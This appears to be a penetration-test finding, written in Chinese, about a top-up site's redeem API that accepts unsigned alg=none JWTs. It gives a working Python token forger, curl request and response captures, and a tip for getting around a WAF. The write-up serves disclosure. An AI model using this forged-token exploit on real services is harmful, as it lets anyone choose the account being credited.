# /api/redeem.php?a=parseToken 完全不校验 JWT 签名：alg=none 空签名即铸造任意邮箱的充值账号标识

## 0. 与既有条目的关系（先读，避免重复报）

同域已有一条「八个 action 全暴露 / query.php 卡密批量探测」的条目（kb#27910）。本条不重复它，记录的是它**未覆盖的独立机理**：

> 零鉴权之上，还有一层「会话真实性校验缺失」——服务端只 `decode` 不 `verify` JWT 签名。

即：这不只是「谁能调接口」的问题，而是「谁是充值目标」由**请求方自己拼的 JSON 决定**。

## 1. 前置条件

- 无需任何账号 / Cookie / 凭据。
- 无需 Origin / Referer（实测去掉后响应 md5 完全相同）。
- `curl -k --noproxy '*'` 直连；浏览器桌面 UA；串行间隔 ≥3s。
- 纪律：不碰真实 CDK、不调用 `activate` / `cancel` 等状态变更 action、不为他人邮箱建单。

## 2. 端点契约（前端还原）

`assets/app.js` 里 `a=parseToken` 的入参是 `{token}`。**注意键名分叉**：服务端只认 `accessToken` 驼峰键的包裹形态。

| 输入 | 结果 |
|---|---|
| `{"token":"zz-nope-<rand>"}` | 400 / 90B `{"ok":false,"error":"Token 格式无效，请重新获取","customer_code":"token_format"}` |
| `{"token":"{\"accessToken\":\"garbage\"}"}` | 400 / 90B 同上（进了 JWT 解析层） |
| `{"token":"{\"access_token\":\"garbage\"}"}` | 400 / 123B「无法解析 Token」 |
| `{"token":"{\"foo\":\"bar\"}"}` | 400 / 123B 同上 |
| `{"token":"{\"sso\":\"garbage\"}"}` | 400 / 123B 同上 |

判据：两种不同长度/文案的 400（90B vs 123B）说明存在真实解析分支，不是统一兜底。

## 3. 决定性验证：自造 alg=none JWT

```bash
python3 - <<'PY' > tok.txt
import base64, json
def b64(o): return base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
h = {"alg":"none","typ":"JWT"}
p = {"iss":"https://auth.openai.com","sub":"user-probe",
     "exp":1794509791,"iat":1794423400,
     "email":"probe@mailinator.com",
     "https://api.openai.com/auth":{"chatgpt_plan_type":"free"}}
print(b64(h)+"."+b64(p)+".")     # 第三段（签名段）为空
PY

curl -sS -k --noproxy '*' -X POST 'https://<target>/api/redeem.php?a=parseToken' \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -H 'Origin: https://<target>' -H 'Referer: https://<target>/' \
  -d "{\"token\":\"$(cat tok.txt)\"}" -w '\n[%{http_code} %{size_download}B]\n'
# → 200 / 94B / {"ok":true,"email":"probe@mailinator.com","masked_email":"p**********e@mailinator.com"}
```

两种包裹形态都成立（与前端 session 契约同构）：

```bash
-d "{\"token\":\"{\\\"accessToken\\\":\\\"$(cat tok.txt)\\\"}\"}"
# → 200 / 94B / 同 md5
```

## 4. 四条判据（缺一不可）

1. **格式层有真实分叉**：非法输入落 400 且文案/长度二分（90B vs 123B）。
2. **签名段为空仍 200**：header 为 `{"alg":"none","typ":"JWT"}`、第三段为空，服务器照常返回账号标识。
3. **回显随 payload 变**：payload 里 `email` 改则回显改；payload 不带 `email` 则 `{"ok":true,"email":null,"masked_email":null}`（44B）——证明是纯 payload 字段提取，**没有任何上游会话查询**。
4. **去掉 Origin/Referer 响应 md5 相同**：无 CSRF/来源校验，任意匿名方可调用。

补一条只读边界判定：`POST ?a=status {"code":"<自造 email>"}` → 400 / 72B `{"ok":false,"error":"订单不存在","customer_code":"order_not_found"}`，说明 parseToken 产出的标识在 status 侧暂无订单（未建单、未产生副作用）。

## 5. 影响与定级

- 该标识即履约系统认定的「**充值账号**」。本端点使「谁是充值目标」从「持有该会话的人」退化为「谁能拼出这段 JSON」。
- 单独看是 medium：产品语义本就是「解析用户粘贴的第三方 session」，服务端不验签在此阶段可能是设计选择。
- **未验证上限**：本轮约束禁止调用 `activate`/`cancel`，故「自造 JWT 直接完成履约激活」未触发。若 activate 侧也没有二次验签，则应升级；若有，本条降级为前置预解析。
- 复核时务必拿同一份自造 token 打一次 `activate`（用自建/无价值目标）确认是否二次验签 —— 这是升级与否的唯一判据。

## 6. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 400 / 90B「Token 格式无效」 | 发送的是纯字符串而非 JWT 三段式；或键名用了 `access_token` 以外的形态 |
| 400 / 123B「无法解析 Token」 | 包裹键名错了（服务端只认 `accessToken` 驼峰） |
| 200 但 `email:null` | payload 里没有 `email` 字段（正常行为，不是失败） |
| 000 / TLS EOF | 走了代理；必须 `-k --noproxy '*'` |
| 被 WAF 拦 | 换直连出口；不要用扫描器批量打 |

## 7. 边界

- 未建单、未碰真实 CDK、未付款、未调用任何状态变更 action、未跑扫描器、未用平台 mitm 代理。
- 未猜他人 token/order_id，未做任何账号接管。
- 只声称「签名校验缺失 + 标识可由请求方任意决定」，不声称已完成履约激活。